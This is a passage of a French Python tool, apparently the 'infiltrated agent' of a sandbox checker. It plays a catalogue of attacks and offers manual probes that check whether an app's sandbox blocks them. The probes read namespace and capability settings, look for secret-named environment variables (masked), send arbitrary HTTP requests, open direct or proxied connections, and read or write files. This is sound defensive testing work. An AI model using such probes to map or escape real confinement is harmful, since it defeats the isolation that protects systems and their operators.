    print(f"Date : {datetime.now(timezone.utc).isoformat(timespec='seconds')} · uid={os.getuid()} · "
          f"hôte={socket.gethostname()} · {len(choix)} attaque(s) sur {len(CATALOGUE)}")
    jouer_tout(choix, a)
    echecs, critiques = afficher()
    if a.json:
        with open(a.json, "w", encoding="utf-8") as f:
            json.dump({"date": datetime.now(timezone.utc).isoformat(), "version_agent": VERSION_AGENT,
                       "selection": [t["id"] for t in choix], "resultats": RESULTATS,
                       "echecs": echecs, "echecs_critiques": critiques}, f, ensure_ascii=False, indent=2)
        print(f"Rapport JSON : {a.json}")
    return 1 if echecs else 0


# ====================================================================== À LA MAIN (agent infiltré)

def dire(passe, detail):
    print(("→ PASSE    " if passe else "→ BLOQUÉ   ") + detail)
    return 0


def v_liste(argv):
    p = argparse.ArgumentParser(prog="agent liste", description="Le catalogue des attaques.")
    p.add_argument("--json", action="store_true", help="sortie JSON (sert à générer la documentation)")
    a = p.parse_args(argv)
    if a.json:
        print(json.dumps([{k: v for k, v in t.items() if k != "fonction"} for t in CATALOGUE],
                         ensure_ascii=False, indent=2))
        return 0
    doit = {BLOQUE: "BLOQUÉE", AUTORISE: "PERMISE", INFO: "(constat)"}
    print("CATALOGUE — rien n'est lancé ici.")
    print("  Doit être BLOQUÉE = une attaque : le bac à sable doit l'empêcher (gravité = ce que ça coûterait si elle passait).")
    print("  Doit être PERMISE = un témoin : l'appli a le droit de le faire (sinon le bac à sable est trop fermé).")
    print("  (constat)         = on observe sans verdict : la règle n'est pas encore décidée.")
    categorie = None
    for t in CATALOGUE:
        if t["categorie"] != categorie:
            categorie = t["categorie"]
            print(f"\n== {categorie} ==")
            print(f"  {'N°':<4} {'Doit être…':<11} {'Gravité':<9} Attaque")
        gravite = "—" if t["gravite"] in ("témoin", "constat") else t["gravite"]
        print(f"  {t['id']:<4} {doit[t['attendu']]:<11} {gravite:<9} {t['nom']}")
    print(f"\n{len(CATALOGUE)} lignes. Pour lancer : sudo sage controler <appli>   (une seule : … --test R04)")
    print("Dans le terminal de « sudo sage infiltrer » : agent attaquer --test R04")
    return 0


def v_qui(argv):
    argparse.ArgumentParser(prog="agent qui-suis-je", description="Ce que l'appli est et voit dans le bac à sable.").parse_args(argv)
    print(f"utilisateur : uid={os.getuid()} gid={os.getgid()} · hôte {socket.gethostname()}")
    try:
        with open("/proc/self/uid_map") as f:
            l = f.read().split()
        print(f"sur la VM   : uid 0 de ce conteneur = uid {l[1]} (isolation {'ABSENTE' if l[1] == '0' else 'active'})")
    except (OSError, IndexError):
        print("sur la VM   : uid_map illisible")
    try:
        with open("/proc/self/status") as f:
            st = {k: v.strip() for k, v in (l.split(":", 1) for l in f if ":" in l)}
        print(f"capacités   : CapEff={st.get('CapEff')} · no-new-privileges={st.get('NoNewPrivs')} · seccomp={st.get('Seccomp')}")
    except OSError:
        pass
    px = proxy()
    print(f"réseau      : passerelle {passerelle() or '?'} · proxy {px[3] if px else 'aucun'} (jeton masqué)")
    for k, v in sorted(os.environ.items()):
        if k.endswith("_BASE_URL"):
            print(f"broker      : {k}={v}")
    secrets = [k for k in os.environ if any(m in k.upper() for m in ("KEY", "TOKEN", "SECRET", "PASSWORD"))]
    print(f"secrets     : {', '.join(f'{k}={masquer(os.environ[k])}' for k in secrets) or 'aucun'}")
    print(f"limites     : mémoire {lire_cgroup('memory.max') or '?'} · processus {lire_cgroup('pids.max') or '?'} · "
          f"processeur {lire_cgroup('cpu.max') or '?'}")
    autres = autres_processus()
    extrait = ", ".join(f"{p} ({nom_processus(p)})" for p in autres[:5]) + (f" et {len(autres) - 5} autre(s)" if len(autres) > 5 else "")
    print(f"autres processus visibles : {extrait or 'aucun'}")
    return 0


def v_url(argv):
    p = argparse.ArgumentParser(prog="agent essayer-url", description="Joindre une adresse web (comme l'appli).")
    p.add_argument("url")
    p.add_argument("--methode", default="GET")
    p.add_argument("--donnees", default=None, help="texte envoyé dans le corps (ex. avec --methode POST)")
    p.add_argument("--entete", action="append", default=[], help="« Nom: valeur » (répétable)")
    p.add_argument("--delai", type=float, default=20.0)
    a = p.parse_args(argv)
    entetes = dict(e.split(":", 1) for e in a.entete if ":" in e)
    o, d = requete_http(a.url, a.delai, a.methode.upper(),
                        a.donnees.encode() if a.donnees is not None else None,
                        {k.strip(): v.strip() for k, v in entetes.items()})
    return dire(o == AUTORISE, f"{a.url} : {d}")


def v_port(argv):
    p = argparse.ArgumentParser(prog="agent essayer-port", description="Ouvrir une connexion vers hôte:port.")
    p.add_argument("hote")
    p.add_argument("port", type=int)
    p.add_argument("--proxy", action="store_true", help="demander le tunnel au proxy nono au lieu d'une connexion directe")
    p.add_argument("--delai", type=float, default=5.0)
    a = p.parse_args(argv)
    if a.proxy:
        try:
            code, ligne = connect_par_proxy(f"{a.hote}:{a.port}", a.delai)
        except (Constat, OSError) as e:
            return dire(False, f"tunnel impossible : {e}")
        return dire(200 <= code < 300, f"{a.hote}:{a.port} par le proxy : {ligne}")
    famille = socket.AF_INET6 if ":" in a.hote else socket.AF_INET
    o, d = connexion_directe(a.hote, a.port, a.delai, famille)
    return dire(o == AUTORISE, d)


def v_fichier(argv):
    p = argparse.ArgumentParser(prog="agent essayer-fichier", description="Lire un fichier, ou lister un dossier.")
    p.add_argument("chemin")
    a = p.parse_args(argv)
    o, d = listing(a.chemin) if os.path.isdir(a.chemin) else lecture(a.chemin)
    return dire(o == AUTORISE, d)


def v_ecrire(argv):
    p = argparse.ArgumentParser(prog="agent essayer-ecrire",
                                description="Écrire un petit fichier de test dans un dossier (effacé aussitôt).")
    p.add_argument("dossier")
    a = p.parse_args(argv)
    o, d = ecriture(os.path.join(a.dossier, "agent_essai_ecriture"))
    return dire(o == AUTORISE, d)


def v_dns(argv):
    p = argparse.ArgumentParser(prog="agent essayer-dns", description="Résoudre un nom.")
    p.add_argument("nom")
    a = p.parse_args(argv)
    try:
        adresses = sorted({i[4][0] for i in socket.getaddrinfo(a.nom, 443)})
        return dire(True, f"{a.nom} → {', '.join(adresses)}")
    except OSError as e:
        return dire(False, f"{a.nom} : {erreur_courte(e)}")


VERBES = {"liste": v_liste, "qui-suis-je": v_qui, "essayer-url": v_url, "essayer-port": v_port,
          "essayer-fichier": v_fichier, "essayer-ecrire": v_ecrire, "essayer-dns": v_dns}

AIDE = """agent — l'agent infiltré du bac à sable (sage)

  agent attaquer [options]           toutes les attaques ; « agent attaquer --help » pour les options
                                     (--categorie reseau,secrets · --test R04,S05 · --sauf X06 · --lourd)
  agent liste                        le catalogue : numéro, gravité, attaque
  agent qui-suis-je                  ce que l'appli est et voit ici (identité, droits, réseau, limites)
  agent essayer-url <url>            joindre une adresse web comme l'appli (--methode POST --donnees …)
  agent essayer-port <hôte> <port>   connexion directe (--proxy : par le proxy nono)
  agent essayer-fichier <chemin>     lire un fichier ou lister un dossier
  agent essayer-ecrire <dossier>     écrire un petit fichier de test (effacé aussitôt)
  agent essayer-dns <nom>            résoudre un nom

Chaque essai répond « PASSE » ou « BLOQUÉ » avec la raison. Rien n'est destructeur, aucun secret n'est affiché."""


def main(argv):
    if argv and argv[0] in ("aide", "-h", "--help"):
        print(AIDE)
        return 0
    if argv and argv[0] in VERBES:
        return VERBES[argv[0]](argv[1:])
    if argv and argv[0] == "attaquer":
        argv = argv[1:]
    return attaquer(argv)   # sans verbe : toutes les attaques (compatibilité avec les anciennes démos)


if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))
